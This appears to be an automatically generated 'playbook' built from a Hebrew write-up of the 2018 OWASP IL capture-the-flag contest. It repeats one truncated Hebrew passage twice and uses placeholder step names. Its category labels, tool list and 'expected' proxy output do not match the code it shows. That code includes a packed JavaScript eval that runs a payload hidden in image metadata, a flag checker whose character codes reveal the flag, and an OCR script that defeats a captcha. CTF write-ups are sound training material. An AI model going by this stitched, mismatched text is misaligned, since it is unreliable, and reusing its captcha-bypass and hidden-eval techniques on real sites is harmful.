# 2018 OWASP IL

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E89EF64128E70B3`
> Repository: Dvd848/CTFs
> Original path: 2018_OWASP-IL/README.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_OWASP-IL/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2018 OWASP IL
**Difficulty:** 

## Description

פתרון - OWASP IL 2018 AppSec CTF מאת Dvd848 &nbsp; הקדמה בתחילת ספטמבר 2018 התקיים CTF של OWASP IL. הוא היה פתוח למשך קצת יותר מיממה וכלל 15 אתגרים ברמות קושי שונות. &nbsp; אתגר 1 – devDucks (רמת קושי קלה, 200 נקודות) &nbsp; הוראות האתגר: URL: http://challenges.owaspil.ctf.today:8089/ פתרון: לחיצה על הקישור מובילה לדף שמציג שגיאת זמן ריצה של פייתון: אפשר לעבור על ה-Traceback ולראות את ה-state של כל פונקציה בזמן השגיאה. למשל, אם מחפשים קוד שנכלל באפליקציה עצמה (בניגוד לקוד של ספריות עזר), מגיעים לקטע הבא: &nbsp; אפשר לראות פה מספר שורות קוד מתוך האפליקציה, אך לא משהו מועיל במיוחד. מה שנראה הרבה יותר מועיל הוא הסמל של ה-Console שמופיע מימין. לחיצה עליו ויש לנו Console אינטראקטיבי! מפה הדרך אל הדגל קצרה: הדגל: OWASP-<REDACTED_FLAG> אתגר 2 - OWASP University (רמת קושי קלה, 250 נקודות) &nbsp; הוראות האתגר: We got anonymous tip about a terrorist in OWASP University, We're afraid s

## Concept

פתרון - OWASP IL 2018 AppSec CTF מאת Dvd848 &nbsp; הקדמה בתחילת ספטמבר 2018 התקיים CTF של OWASP IL. הוא היה פתוח למשך קצת יותר מיממה וכלל 15 אתגרים ברמות קושי שונות. &nbsp; אתגר 1 – devDucks (רמת קושי קלה, 200 נקודות) &nbsp; הוראות האתגר: URL: http://challenges.owaspil.ctf.today:8089/ פתרון: לחיצה על הקישור מובילה לדף שמציג שגיאת זמן ריצה של פייתון: אפשר לעבור על ה-Traceback ולראות את ה-state של כל פונקציה בזמן השגיאה. למשל, אם מחפשים קוד שנכלל באפליקציה עצמה (בניגוד לקוד של ספריות עזר), מגיעים לקטע הבא: &nbsp; אפשר לראות פה מספר שורות קוד מתוך האפליקציה, אך לא משהו מועיל במיוחד. מה שנראה הרבה יותר מועיל הוא הסמל של ה-Console שמופיע מימין. לחיצה עליו ויש לנו Console אינטראקטיבי! מפה הדרך אל הדגל קצרה: הדגל: OWASP-<REDACTED_FLAG> אתגר 2 - OWASP University (רמת קושי קלה, 250 נקודות) &nbsp; הוראות האתגר: We got anonymous tip about a terrorist in OWASP University, We're afraid s

## Objective

Reproduce the documented solution for 2018 OWASP IL and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

sqlmap, curl, python, file, exiftool, wireshark, openssl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

eval(function(p,a,c,k,e,r){e=function(c){return c.toString(a)};if(!''.replace(/^/,String)){while(c--)r[e(c)]=k[c]||e(c);k=[function(e){return r[e]}];e=function(){return'\\w+'};c=1};while(c--)if(k[c])p=p.replace(new RegExp('\\b'+e(c)+'\\b','g'),k[c]);return p}('7(0(){9},c);"e 4";5.6=1;0 1(){8 a=b.3("d");2.f(a,0(){g(h(2.i(j,"k").l("").m().n("")))})}',24,24,'function|getExif|EXIF|getElementById|strict|window|onload|setInterval|var|debugger||document|100|profileImage|use|getData|eval|atob|getTag|this|Model|split|reverse|join'.split('|'),0,{}))

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
setInterval(function(){debugger},100);
"use strict";
window.onload=getExif;
function getExif(){
     var a=document.getElementById("profileImage");
     EXIF.getData(a,function(){ eval(atob(EXIF.getTag(this,"Model")
.split("").reverse().join("")))})
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
function verify(a)
{
    if(a.charCodeAt(0x0)=="79"&&a.charCodeAt(0x1)=="87"&&a.charCodeAt(0x2)=="65"&&a.charCodeAt(0x3)=="83"&&a.charCodeAt(0x4)=="80"&&a.charCodeAt(0x5)=="45"&&a.charCodeAt(0x6)=="73"&&a.charCodeAt(0x7)=="76"&&a.charCodeAt(0x8)=="123"&&a.charCodeAt(0x9)=="74"&&a.charCodeAt(0xa)=="52"&&a.charCodeAt(0xb)=="118"&&a.charCodeAt(0xc)=="52"&&a.charCodeAt(0xd)=="83"&&a.charCodeAt(0xe)=="99"&&a.charCodeAt(0xf)=="114"&&a.charCodeAt(0x10)=="49"&&a.charCodeAt(0x11)=="112"&&a.charCodeAt(0x12)=="116"&&a.charCodeAt(0x13)=="78"&&a.charCodeAt(0x14)=="105"&&a.charCodeAt(0x15)=="110"&&a.charCodeAt(0x16)=="106"&&a.charCodeAt(0x17)=="52"&&a.charCodeAt(0x18)=="33"&&a.charCodeAt(0x19)=="125")
    {
        console.log("Contratz! You got the flag!\nFlag: "+a)
    }
    else
    {
        console.log("You are so wrong.. :)")
    }
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```javascript
a = Array();
a[0x0]="79"; a[0x1]="87"; a[0x2]="65"; a[0x3]="83"; a[0x4]="80"; a[0x5]="45"; 
a[0x6]="73"; a[0x7]="76"; a[0x8]="123"; a[0x9]="74"; a[0xa]="52"; a[0xb]="118"; 
a[0xc]="52"; a[0xd]="83"; a[0xe]="99"; a[0xf]="114"; a[0x10]="49"; a[0x11]="112"; 
a[0x12]="116"; a[0x13]="78"; a[0x14]="105"; a[0x15]="110"; a[0x16]="106"; 
a[0x17]="52"; a[0x18]="33"; a[0x19]="125";
s = "";
for (var i in a) {
    s += String.fromCharCode(a[i]);
}
console.log(s);
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
from PIL import Image
import pytesseract
import requests
 
CAPTCHA_BASE_URL = 'http://challenges.owaspil.ctf.today:8088'
with requests.Session() as s:
    for i in range(45):
           print ("-" * 15)
           print (i)
           url = CAPTCHA_BASE_URL + '/captcha.php'
           response = s.get(url, stream=True)
          
           guess = pytesseract.image_to_string(Image.open(response.raw))
           print (guess)
          
           payload = {'captcha': guess, "submit": ""}
           response = s.post(CAPTCHA_BASE_URL, data=payload)
           if "flag" in response.text:
                print (response.text)
                break
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** {target_ip}:3130     Brazil
{target_ip}:40057   Spain
{target_ip}:42273     Russia

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_OWASP-IL/README.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_OWASP-IL/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
